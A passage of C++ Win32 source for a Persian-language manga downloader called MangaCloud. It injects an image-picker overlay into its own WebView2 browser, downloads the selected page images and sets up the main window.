L"ov.style.display='flex';ov.style.alignItems='center';"
L"ov.style.justifyContent='center';ov.style.direction='rtl';"
L"var box=mk('div');"
L"box.style.background='linear-gradient(180deg,#171b24,#10141c)';"
L"box.style.border='1px solid #2a3242';"
L"box.style.borderRadius='18px';box.style.padding='16px';"
L"box.style.boxShadow='0 24px 60px rgba(0,0,0,.7)';"
L"box.style.display='flex';box.style.flexDirection='column';"
L"box.style.gap='12px';box.style.width='min(640px,94vw)';"
L"box.style.maxHeight='80vh';box.style.boxSizing='border-box';"
L"var h=mk('div');"
L"h.style.display='flex';h.style.alignItems='center';h.style.gap='8px';"
L"var tt=mk('div');tt.style.flex='1';tt.style.minWidth='0';"
L"var t1=mk('div');"
L"t1.textContent='\u067E\u0648\u0634\u0647\u200C\u0647\u0627\u06CC \u0639\u06A9\u0633 ('+order.length+')';"
L"t1.style.fontWeight='800';t1.style.fontSize='15px';"
L"t1.style.color='#e7ebf3';"
L"var t2=mk('div');"
L"t2.textContent='\u06A9\u0644\u06CC\u06A9 = \u0627\u0646\u062A\u062E\u0627\u0628 \u2022 \u0646\u06AF\u0647\u200C\u062F\u0627\u0634\u062A\u0646 \u0631\u0648\u06CC \u0639\u06A9\u0633 = \u067E\u06CC\u0634\u200C\u0646\u0645\u0627\u06CC\u0634 \u06A9\u0627\u0645\u0644';"
L"t2.style.fontSize='11.5px';t2.style.color='#8a93a8';"
L"t2.style.marginTop='2px';"
L"tt.appendChild(t1);tt.appendChild(t2);h.appendChild(tt);"
L"function mkBtn(txt){var b=mk('button');b.type='button';"
L"b.textContent=txt;b.style.border='0';b.style.background='#2d3649';"
L"b.style.color='#c8ceda';b.style.fontFamily='inherit';"
L"b.style.fontSize='11.5px';b.style.fontWeight='700';"
L"b.style.borderRadius='10px';b.style.padding='5px 10px';"
L"b.style.cursor='pointer';return b}"
L"var allB=mkBtn('\u0647\u0645\u0647'),nonB=mkBtn('\u0647\u06CC\u0686');"
L"allB.style.marginLeft='6px';"
L"h.appendChild(allB);h.appendChild(nonB);"
L"box.appendChild(h);"
L"var listEl=mk('div');"
L"listEl.style.overflow='auto';listEl.style.display='flex';"
L"listEl.style.flexDirection='column';listEl.style.gap='8px';"
L"listEl.style.paddingTop='10px';listEl.style.minWidth='0';"
L"box.appendChild(listEl);"
L"var rows=[];"
L"for(var fi=0;fi<order.length;fi++){"
L"(function(idx){"
L"var fk=order[idx];var arr=folders[fk];"
L"var row=mk('div');"
L"row.style.background='#1a1f2b';row.style.border='2px solid #232b3b';"
L"row.style.borderRadius='14px';row.style.padding='10px 12px';"
L"row.style.display='flex';row.style.flexDirection='column';"
L"row.style.gap='8px';row.style.cursor='pointer';"
L"row.style.boxSizing='border-box';"
L"var top=mk('div');"
L"top.style.display='flex';top.style.alignItems='center';"
L"top.style.gap='10px';"
L"var cb=mk('input');cb.type='checkbox';"
L"cb.style.width='17px';cb.style.height='17px';"
L"cb.style.accentColor='#ff4a3d';cb.style.flex='none';"
L"var name=mk('div');"
L"name.textContent=String.fromCharCode(0x200E)+shortF(fk);"
L"name.style.flex='1';name.style.minWidth='0';"
L"name.style.direction='ltr';name.style.textAlign='left';"
L"name.style.color='#e7ebf3';name.style.fontSize='12.5px';"
L"name.style.wordBreak='break-all';name.style.lineHeight='1.6';"
L"var cnt=mk('div');cnt.style.background='#2d3649';"
L"cnt.style.borderRadius='10px';cnt.style.color='#fff';"
L"cnt.style.fontSize='11.5px';cnt.style.fontWeight='700';"
L"cnt.style.padding='3px 10px';cnt.style.flex='none';"
L"var exp=mkBtn('\u067E\u06CC\u0634\u200C\u0646\u0645\u0627\u06CC\u0634');exp.style.flex='none';"
L"top.appendChild(cb);top.appendChild(name);"
L"top.appendChild(cnt);top.appendChild(exp);"
L"row.appendChild(top);"
L"var strip=mk('div');"
L"strip.style.display='flex';strip.style.gap='6px';"
L"strip.style.overflow='hidden';"
L"for(var s=0;s<arr.length&&s<4;s++){"
L"(function(si){"
L"var d=mk('div');"
L"d.style.width='58px';d.style.height='58px';d.style.flex='none';"
L"d.style.borderRadius='10px';"
L"d.style.background='#232b3b';"
L"d.style.border='1px solid #2a3242';"
L"thumb(d,arr[si]);"
L"armHold(d,arr[si]);"
L"strip.appendChild(d)"
L"})(s)}"
L"row.appendChild(strip);"
L"var grid=mk('div');"
L"grid.style.display='none';"
L"grid.style.gridTemplateColumns='repeat(auto-fill,minmax(86px,1fr))';"
L"grid.style.gap='6px';"
L"var cells=[];"
L"for(var g=0;g<arr.length;g++){"
L"(function(gi){"
L"var dd=mk('div');"
L"dd.style.width='100%';dd.style.aspectRatio='2/3';"
L"dd.style.borderRadius='10px';"
L"dd.style.background='#232b3b';"
L"thumb(dd,arr[gi]);"
L"dd.style.border='2px solid transparent';dd.style.opacity='0.35';"
L"dd.style.cursor='pointer';dd.style.position='relative';"
L"dd.style.boxSizing='border-box';"
L"var no=mk('span');no.textContent=String(rank[arr[gi]]||(gi+1));"
L"no.style.position='absolute';no.style.bottom='3px';"
L"no.style.left='3px';no.style.background='rgba(0,0,0,.65)';"
L"no.style.color='#fff';no.style.fontSize='10px';"
L"no.style.borderRadius='6px';no.style.padding='1px 5px';"
L"dd.appendChild(no);"
L"dd.onclick=function(ev){ev.stopPropagation();"
L"if(dd.__held){dd.__held=0;return}"
L"if(picks[fk][arr[gi]]){delete picks[fk][arr[gi]]}"
L"else{picks[fk][arr[gi]]=1}"
L"refreshAll()};"
L"armHold(dd,arr[gi]);"
L"grid.appendChild(dd);cells.push(dd)}"
L")(g)}"
L"row.appendChild(grid);"
L"exp.onclick=function(ev){ev.stopPropagation();"
L"var open=grid.style.display==='none';"
L"grid.style.display=open?'grid':'none';"
L"strip.style.display=open?'none':'flex';"
L"exp.textContent=open?'\u0628\u0633\u062A\u0646':'\u067E\u06CC\u0634\u200C\u0646\u0645\u0627\u06CC\u0634'};"
L"cb.onclick=function(ev){ev.stopPropagation()};"
L"cb.onchange=function(){picks[fk]={};"
L"if(cb.checked)addAll(fk);refreshAll()};"
L"row.onclick=function(){cb.checked=!cb.checked;"
L"if(cb.onchange)cb.onchange()};"
L"listEl.appendChild(row);"
L"rows.push({fk:fk,cb:cb,cnt:cnt,row:row,cells:cells,arr:arr})"
L"})(fi)}"
L"function refreshAll(){"
L"for(var r=0;r<rows.length;r++){"
L"var rw=rows[r];var n=0;var a=rw.arr;"
L"for(var z=0;z<a.length;z++)if(picks[rw.fk][a[z]])n++;"
L"rw.cb.checked=n>0;"
L"rw.row.style.borderColor=(n>0)?'#ff4a3d':'#232b3b';"
L"rw.cnt.textContent=(n===a.length)?(a.length+' \u0639\u06A9\u0633'):(n+'/'+a.length);"
L"for(var z2=0;z2<a.length&&z2<rw.cells.length;z2++){"
L"var on=!!picks[rw.fk][a[z2]];"
L"rw.cells[z2].style.opacity=on?'1':'0.35';"
L"rw.cells[z2].style.borderColor=on?'#ff4a3d':'transparent'}}}"
L"refreshAll();"
L"var btns=mk('div');"
L"btns.style.display='flex';btns.style.gap='8px';"
L"var okB=mk('button');okB.type='button';okB.textContent='\u0627\u062F\u0627\u0645\u0647';"
L"okB.style.border='0';okB.style.cursor='pointer';"
L"okB.style.fontWeight='700';okB.style.fontSize='13px';"
L"okB.style.color='#fff';okB.style.borderRadius='10px';"
L"okB.style.padding='10px 18px';okB.style.fontFamily='inherit';"
L"okB.style.background='linear-gradient(135deg,#ff4a3d,#c9271c)';"
L"okB.style.flex='1';"
L"var noB=mk('button');noB.type='button';noB.textContent='\u0627\u0646\u0635\u0631\u0627\u0641';"
L"noB.style.border='0';noB.style.cursor='pointer';"
L"noB.style.fontWeight='700';noB.style.fontSize='13px';"
L"noB.style.color='#c8ceda';noB.style.borderRadius='10px';"
L"noB.style.padding='10px 18px';noB.style.fontFamily='inherit';"
L"noB.style.background='#2d3649';"
L"btns.appendChild(noB);btns.appendChild(okB);"
L"box.appendChild(btns);"
L"ov.appendChild(box);"
L"(document.body||document.documentElement).appendChild(ov);"
L"function closeOv(){try{if(ov.parentNode)"
L"ov.parentNode.removeChild(ov)}catch(e){}}"
L"allB.onclick=function(ev){ev.stopPropagation();"
L"for(var q=0;q<order.length;q++){picks[order[q]]={};"
L"addAll(order[q])}"
L"refreshAll()};"
L"nonB.onclick=function(ev){ev.stopPropagation();"
L"for(var q2=0;q2<order.length;q2++)picks[order[q2]]={};"
L"refreshAll()};"
L"okB.onclick=function(){"
L"/* \u0627\u0646\u062A\u062E\u0627\u0628 \u0628\u0647 \u062A\u0631\u062A\u06CC\u0628\u0650 \u0633\u0646\u062F \u2014 \u0639\u06A9\u0633 \u06F1\u060C \u06F2\u060C \u2026 */"
L"var sel=[];"
L"for(var q3=0;q3<URLS.length;q3++){"
L"var u2=URLS[q3];"
L"var f2=folderOf(u2);"
L"if(picks[f2]&&picks[f2][u2])sel.push(u2)}"
L"if(!sel.length){try{alert('\u0647\u06CC\u0686 \u0639\u06A9\u0633\u06CC \u0627\u0646\u062A\u062E\u0627\u0628 \u0646\u0634\u062F')}catch(e){}return}"
L"var sent=false;"
L"try{if(window.__mtWv2&&window.__mtWv2.postMessage){"
L"window.__mtWv2.postMessage(JSON.stringify(sel));sent=true}}catch(e2){}"
L"if(!sent){try{alert('\u0627\u06CC\u0646 \u0635\u0641\u062D\u0647 \u0627\u062C\u0627\u0632\u0647\u0654 \u06AF\u0641\u062A\u06AF\u0648 \u0628\u0627 \u0627\u067E \u0631\u0627 \u0646\u0645\u06CC\u200C\u062F\u0647\u062F')}"
L"catch(e3){}return}"
L"closeOv()};"
L"noB.onclick=closeOv;"
L"ov.onclick=function(ev){if(ev.target===ov)closeOv()};"
L"}catch(e){try{if(window.__mtWv2&&window.__mtWv2.postMessage)"
L"window.__mtWv2.postMessage('[]')}catch(e2){}}"
L"})()";

static std::wstring MtFolderOverlayJs(
        const std::vector<std::wstring> &urls) {
    std::wstring arr = L"[";
    for (size_t i = 0; i < urls.size(); i++) {
        if (i)
            arr += L",";
        arr += MtJsQuote(urls[i]);
    }
    arr += L"]";
    std::wstring js = MT_FOLDER_OVERLAY_JS;
    const std::wstring ph = L"__MT_URLS__";
    size_t p = js.find(ph);
    if (p != std::wstring::npos)
        js.replace(p, ph.size(), arr);
    return js;
}

static void MtShowFolderOverlay(void) {
    if (g_webBr == NULL)
        return;
    std::vector<std::wstring> all;
    {
        std::set<std::wstring> seen;
        for (size_t i = 0; i < g_domOrder.size(); i++)
            if (seen.insert(g_domOrder[i]).second)
                all.push_back(g_domOrder[i]);
        for (size_t i = 0; i < g_recNet.size(); i++)
            if (seen.insert(g_recNet[i]).second)
                all.push_back(g_recNet[i]);
        for (size_t i = 0; i < g_foundStore.size(); i++)
            if (seen.insert(g_foundStore[i]).second)
                all.push_back(g_foundStore[i]);
    }
    if (all.empty()) {
        MessageBoxW(g_hwnd,
            L"\u0647\u06CC\u0686 \u0639\u06A9\u0633\u06CC \u0636\u0628\u0637 \u0646\u0634\u062F \u2014 \u0627\u0648\u0644 \u00AB\u0634\u0631\u0648\u0639 \u0636\u0628\u0637\u00BB \u0631\u0627 \u0628\u0632\u0646\u060C \u0635\u0641\u062D\u0647 \u0641\u0635\u0644 \u0631\u0627 \u0628\u0627\u0632 \u06A9\u0646 \u0648 \u0648\u0631\u0642 \u0628\u0632\u0646",
            L"\u0645\u0627\u0646\u06AF\u0627 \u06A9\u0644\u0648\u062F",
            MB_OK | MB_ICONINFORMATION | MB_RTLREADING | MB_RIGHT);
        if (g_lblStatus != NULL)
            SetWindowTextW(g_lblStatus, L"\u2014");
        return;
    }
    std::wstring js = MtFolderOverlayJs(all);
    g_webBr->ExecuteScript(js.c_str(), &g_execNoop);
    MtLog("folder overlay injected");
}

static void MtStartDownload(const std::vector<std::wstring> &urls) {
    g_dlUrls = urls;
    g_dlData.assign(urls.size(), L"");
    g_dlChunkBuf.clear();
    g_dlNext = 0;
    g_dlDone = 0;
    g_dlOk = 0;
    g_dlBad = 0;
    g_dlSlotIdx[0] = -1;
    g_dlSlotIdx[1] = -1;
    g_dlSlotIdx[2] = -1;
    if (g_lblStatus != NULL)
        SetWindowTextW(g_lblStatus, L"\u2B07 0/\u2026");
    for (int s = 0; s < 3 && g_webBr != NULL; s++) {
        if (g_dlNext >= g_dlUrls.size())
            break;
        g_dlSlotIdx[s] = (int)g_dlNext;
        g_webBr->ExecuteScript(
            MtDlOneJs((int)g_dlNext, s, MtJsQuote(g_dlUrls[g_dlNext])).c_str(),
            &g_execNoop);
        g_dlNext++;
    }
}

HRESULT MtExecHandler::MtExecImpl(int mode, HRESULT errorCode,
                                  LPCWSTR resultObjectAsJson) {
    if (FAILED(errorCode)) {
        if (mode == 4 && !g_fillUrl.empty()) {
            PostMessage(g_hwnd, WM_APP_NAV_FILL, 0, 0);
            PostMessage(g_hwnd, WM_APP_FILL_DONE, 0, 0);
        }
        if (mode == 3) {
            g_brTarget = g_lastSite.empty() ? BROWSER_HOME : g_lastSite;
            MtShowBrowser();
            if (g_webBr != NULL && !g_brTarget.empty()) {
                g_webBr->Navigate(MtFixSiteUrl(g_brTarget).c_str());
                g_brTarget.clear();
            }
        }
        return S_OK;
    }
    if (mode == 2) {
        std::vector<std::wstring> links;
        MtParseMaybeWrapped(resultObjectAsJson, links);
        if (g_recording) {
            for (size_t i = 0; i < links.size(); i++)
                MtFoundAdd(links[i]);
            int n = MtRecCount();
            if (g_lblStatus != NULL)
                SetWindowTextW(g_lblStatus,
                    (L"\u25CF " + std::to_wstring(n)
                     + L" \u0639\u06A9\u0633 \u0636\u0628\u0637"
                       L" \u0634\u062F").c_str());
        } else {
            MtSetStatusCount((int)links.size());
        }
        return S_OK;
    }
    if (mode == 3) {
        if (g_aisLoginPending) {
            g_brTarget = MT_AIS_URL;
            return S_OK;
        }
        std::wstring u = MtParseJsonString(resultObjectAsJson);
        std::wstring target;
        if (u.empty() || u == L"__MT_MANY__") {
            target = g_lastSite.empty() ? BROWSER_HOME : g_lastSite;
        } else if (_wcsnicmp(u.c_str(), L"http", 4) == 0) {
            target = u;
        } else {
            target = MtSearchOrUrl(u);
        }
        MtLog("field read: target decided");
        if (g_webBr != NULL) {
            MtLog("field read: show + navigate");
            MtShowBrowser();
            g_webBr->Navigate(MtFixSiteUrl(target).c_str());
        } else {
            g_brTarget = target;
        }
        return S_OK;
    }
    if (mode == 4) {
        const wchar_t *s = resultObjectAsJson ? resultObjectAsJson : L"0";
        if (wcsstr(s, L"1") != NULL) {
            PostMessage(g_hwnd, WM_APP_FILL_DONE, 1, 0);
        } else if (!g_fillUrl.empty()) {
            PostMessage(g_hwnd, WM_APP_NAV_FILL, 0, 0);
            PostMessage(g_hwnd, WM_APP_FILL_DONE, 0, 0);
        }
        return S_OK;
    }
    if (mode == 5) {
        const wchar_t *s = resultObjectAsJson ? resultObjectAsJson : L"";
        BOOL onR = (wcsstr(s, L"R") != NULL);
        BOOL onH = (wcsstr(s, L"H") != NULL);
        if (onR != g_readerMode || onH != g_overlayHidden) {
            g_readerMode = onR;
            g_overlayHidden = onH;
            if (g_btnGlobe != NULL) {
                ShowWindow(g_btnGlobe, MtGlobeAllowed() ? SW_SHOW : SW_HIDE);
            }
        }
        return S_OK;
    }
    if (mode == 9) {
        std::vector<std::wstring> links;
        if (!MtParseMaybeWrapped(resultObjectAsJson, links)
                || links.empty()) {
            PostMessage(g_hwnd, WM_APP_DL_EMPTY, 0, 0);
            return S_OK;
        }
        g_selUrls = links;
        if (links.size() == 1 && MtIsMangaPlusUrl(links[0])) {
            PostMessage(g_hwnd, WM_APP_DO_EXTRACT, 1, 0);
            return S_OK;
        }
        PostMessage(g_hwnd, WM_APP_DO_EXTRACT, 2, 0);
        return S_OK;
    }
    if (mode == 15) {
        std::vector<std::wstring> links;
        MtParseMaybeWrapped(resultObjectAsJson, links);
        g_domOrder = links;
        for (size_t i = 0; i < links.size(); i++)
            MtFoundAdd(links[i]);
        PostMessage(g_hwnd, WM_APP_SHOW_FOLDERS, 0, 0);
        return S_OK;
    }
    if (mode == 10 || mode == 13 || mode == 14) {
        int slot = mode - 10;
        int idx = g_dlSlotIdx[slot];
        if (idx >= 0 && idx < (int)g_dlData.size()) {
            std::wstring d = MtParseJsonString(
                resultObjectAsJson ? resultObjectAsJson : L"");
            if (d.size() > 32 && d.compare(0, 5, L"data:") == 0) {
                g_dlData[idx] = d;
                g_dlOk++;
            } else {
                g_dlBad++;
            }
            g_dlDone++;
        }
        wchar_t sb[64];
        swprintf(sb, 64, L"\u2B07 %d/%d", g_dlDone, (int)g_dlUrls.size());
        if (g_lblStatus != NULL)
            SetWindowTextW(g_lblStatus, sb);
        if (g_dlNext < g_dlUrls.size()) {
            PostMessage(g_hwnd, WM_APP_DL_STEP, (WPARAM)slot, 0);
            return S_OK;
        }
        if ((size_t)g_dlDone < g_dlUrls.size())
            return S_OK;
        if (g_dlOk > 0 && g_webApp != NULL) {
            PostMessage(g_hwnd, WM_APP_UP_START, 0, 0);
        } else {
            PostMessage(g_hwnd, WM_APP_DL_FAIL, 0, 0);
        }
        return S_OK;
    }
    if (mode == 12) {
        std::wstring s = MtParseJsonString(
            resultObjectAsJson ? resultObjectAsJson : L"");
        int ok = _wtoi(s.c_str());
        size_t slash = s.find(L'/');
        int total = (slash != std::wstring::npos)
            ? _wtoi(s.c_str() + slash + 1) : 1;
        if (total <= 0)
            total = 1;
        g_upPolls++;
        wchar_t sb[64];
        swprintf(sb, 64, L"\u2B06 %d/%d", ok, g_dlOk);
        if (g_lblStatus != NULL)
            SetWindowTextW(g_lblStatus, sb);
        PostMessage(g_hwnd, WM_APP_UP_POLL, (WPARAM)ok, (LPARAM)total);
        return S_OK;
    }
    if (mode != 0 || g_webApp == NULL)
        return S_OK;
    std::vector<std::wstring> links;
    if (!MtParseMaybeWrapped(resultObjectAsJson, links) || links.empty()) {
        PostMessage(g_hwnd, WM_APP_DL_EMPTY, 0, 0);
        return S_OK;
    }
    g_selUrls = links;
    PostMessage(g_hwnd, WM_APP_DO_EXTRACT, 1, 0);
    return S_OK;
}

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR cmdLine, int nCmdShow) {
    typedef BOOL(WINAPI *SetDpiCtxFn)(HANDLE value);

    (void)hPrev; (void)cmdLine;

    MtInitLogPath();
    InitializeCriticalSection(&g_aisCs);
    InitializeCriticalSection(&g_ncryptCs);
    SetUnhandledExceptionFilter(MtCrashFilter);
    MtLog("WinMain — MangaCloud v1.14.387 (DOM-order extraction + fixed collect JS + robust hold preview)");
    {
        WCHAR mv[16];
        DWORD mn = GetEnvironmentVariableW(L"MANGA_SMOKE", mv, 15);
        if (mn > 0 && mn < 15 && mv[0] == L'2')
            g_smokeBrowser = TRUE;
    }

    g_hInst = hInst;

    HMODULE user32 = GetModuleHandleW(L"user32.dll");
    if (user32 != NULL) {
        SetDpiCtxFn setCtx =
            (SetDpiCtxFn)(void *)(uintptr_t)GetProcAddress(user32, "SetProcessDpiAwarenessContext");
        if (setCtx != NULL)
            setCtx((HANDLE)(INT_PTR)-4);
    }
    CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);

    g_barBrush = CreateSolidBrush(CLR_BAR);
    g_urlBrush = CreateSolidBrush(CLR_URLBG);
    g_brBarBrush = CreateSolidBrush(CLR_BRBAR);
    g_font = CreateFontW(-15, 0, 0, 0, FW_NORMAL, 0, 0, 0,
                         DEFAULT_CHARSET, OUT_DEFAULT_PRECIS,
                         CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY,
                         DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
    g_fontFail = CreateFontW(-21, 0, 0, 0, FW_BOLD, 0, 0, 0,
                             DEFAULT_CHARSET, OUT_DEFAULT_PRECIS,
                             CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY,
                             DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
    g_fontBold = CreateFontW(-16, 0, 0, 0, FW_BOLD, 0, 0, 0,
                             DEFAULT_CHARSET, OUT_DEFAULT_PRECIS,
                             CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY,
                             DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");

    WNDCLASSEXW wc;
    ZeroMemory(&wc, sizeof(wc));
    wc.cbSize = sizeof(wc);
    wc.style = CS_HREDRAW | CS_VREDRAW;
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hIcon = LoadIconW(hInst, MAKEINTRESOURCEW(1));
    wc.hIconSm = wc.hIcon;
    wc.hCursor = LoadCursorW(NULL, (LPCWSTR)IDC_ARROW);
    wc.hbrBackground = g_barBrush;
    wc.lpszClassName = L"MangaCloudWnd";
    RegisterClassExW(&wc);

    WNDCLASSEXW bc;
    ZeroMemory(&bc, sizeof(bc));
    bc.cbSize = sizeof(bc);
    bc.style = CS_HREDRAW | CS_VREDRAW;
    bc.lpfnWndProc = BrWndProc;
    bc.hInstance = hInst;
    bc.hIcon = LoadIconW(hInst, MAKEINTRESOURCEW(1));
    bc.hIconSm = bc.hIcon;
    bc.hCursor = LoadCursorW(NULL, (LPCWSTR)IDC_ARROW);
    bc.hbrBackground = g_barBrush;
    bc.lpszClassName = L"MangaCloudBrWnd";
    RegisterClassExW(&bc);

    WNDCLASSEXW mc;
    ZeroMemory(&mc, sizeof(mc));
    mc.cbSize = sizeof(mc);
    mc.style = CS_HREDRAW | CS_VREDRAW;
    mc.lpfnWndProc = MenuWndProc;
    mc.hInstance = hInst;
    mc.hCursor = LoadCursorW(NULL, (LPCWSTR)IDC_ARROW);
    mc.hbrBackground = g_brBarBrush;
    mc.lpszClassName = L"MangaCloudMenuWnd";
    RegisterClassExW(&mc);

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    int ww = sw < 1320 ? (sw > 40 ? sw - 40 : sw) : 1280;
    int wh = sh < 900 ? (sh > 80 ? sh - 80 : sh) : 820;
    int x = sw > ww ? (sw - ww) / 2 : 0;
    int y = sh > wh ? (sh - wh) / 2 : 0;

    g_hwnd = CreateWindowExW(0, L"MangaCloudWnd", APP_TITLE,
                             WS_OVERLAPPEDWINDOW, x, y, ww, wh,
                             NULL, NULL, hInst, NULL);
    if (g_hwnd == NULL) {
        MtLog("CreateWindow failed");
        if (GetEnvironmentVariableW(L"MANGA_SMOKE", NULL, 0) == 0) {
            MessageBoxW(NULL,
                L"\u067E\u0646\u062C\u0631\u0647 \u0633\u0627\u062E\u062A\u0647 \u0646\u0634\u062F \u2014 \u0645\u0633\u06CC\u0631 \u0627\u067E \u062F\u0631 \u0645\u0631\u0648\u0631\u06AF\u0631 \u0628\u0627\u0632 \u0645\u06CC\u200C\u0634\u0648\u062F.",
                L"\u0645\u0627\u0646\u06AF\u0627 \u06A9\u0644\u0648\u062F",
                MB_OK | MB_ICONERROR | MB_RTLREADING | MB_RIGHT);
        }
        ShellExecuteW(NULL, L"open", APP_URL, NULL, NULL, SW_SHOWNORMAL);
        return 1;
    }
    MtDarkTitleBar(g_hwnd);

    g_btnGlobe = CreateWindowExW(0, L"BUTTON",
        L"\u0645\u0631\u0648\u0631\u06AF\u0631 \u062F\u0627\u062E\u0644\u06CC",
        WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
        14, 14, FAB_SIZE, FAB_SIZE, g_hwnd,
        (HMENU)(INT_PTR)ID_BTN_GLOBE, hInst, NULL);
    SetWindowRgn(g_btnGlobe, CreateEllipticRgn(0, 0, FAB_SIZE, FAB_SIZE),
                 TRUE);

    g_lblFailTitle = CreateWindowExW(0, L"STATIC",
        L"\u0648\u0627\u0628\u0633\u062A\u06AF\u06CC\u0650 \u0648\u0628 \u0622\u0645\u0627\u062F\u0647 \u0646\u06CC\u0633\u062A",
        WS_CHILD | SS_RIGHT | SS_CENTERIMAGE,
        0, 0, 400, 40, g_hwnd, (HMENU)(INT_PTR)ID_LBL_STATUS,
        hInst, NULL);
    g_lblFailBody = CreateWindowExW(0, L"STATIC", MT_FAIL_BODY,
        WS_CHILD | SS_RIGHT,
        0, 0, 500, 200, g_hwnd, (HMENU)(INT_PTR)ID_LBL_STATUS,
        hInst, NULL);
    g_btnWv2Dl = CreateWindowExW(0, L"BUTTON",
        L"\u2B07 \u062F\u0627\u0646\u0644\u0648\u062F WebView2",
        WS_CHILD | BS_OWNERDRAW,
        0, 0, 260, 44, g_hwnd, (HMENU)(INT_PTR)ID_BTN_WV2DL, hInst, NULL);
    g_btnSysBr = CreateWindowExW(0, L"BUTTON",
        L"\U0001F310 \u0628\u0627\u0632 \u06A9\u0631\u062F\u0646 \u0627\u067E \u062F\u0631 \u0645\u0631\u0648\u0631\u06AF\u0631",
        WS_CHILD | BS_OWNERDRAW,
        0, 0, 260, 44, g_hwnd, (HMENU)(INT_PTR)ID_BTN_SYSBR, hInst, NULL);
    g_btnRetry = CreateWindowExW(0, L"BUTTON",
        L"\u21BB \u062A\u0644\u0627\u0634 \u062F\u0648\u0628\u0627\u0631\u0647",
        WS_CHILD | BS_OWNERDRAW,
        0, 0, 260, 44, g_hwnd, (HMENU)(INT_PTR)ID_BTN_RETRY, hInst, NULL);
    SendMessageW(g_lblFailTitle, WM_SETFONT, (WPARAM)g_fontFail, TRUE);
    SendMessageW(g_lblFailBody, WM_SETFONT, (WPARAM)g_font, TRUE);
    SendMessageW(g_btnWv2Dl, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
    SendMessageW(g_btnSysBr, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
    SendMessageW(g_btnRetry, WM_SETFONT, (WPARAM)g_fontBold, TRUE);

    ShowWindow(g_hwnd, nCmdShow);
    UpdateWindow(g_hwnd);
    LayoutApp();
    SetTimer(g_hwnd, TIMER_RECOUNT, 3000, NULL);
    SetTimer(g_hwnd, TIMER_READER, 900, NULL);

    TryStartEnv();

    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0) > 0) {
#if MT_HAS_SEH
        __try {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        } __except (MtSehLog("dispatch", GetExceptionInformation())) {
            MtLog("dispatch: exception swallowed — continuing");
        }
#else
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
#endif
    }
    MtLog("exit");
    return (int)msg.wParam;
}
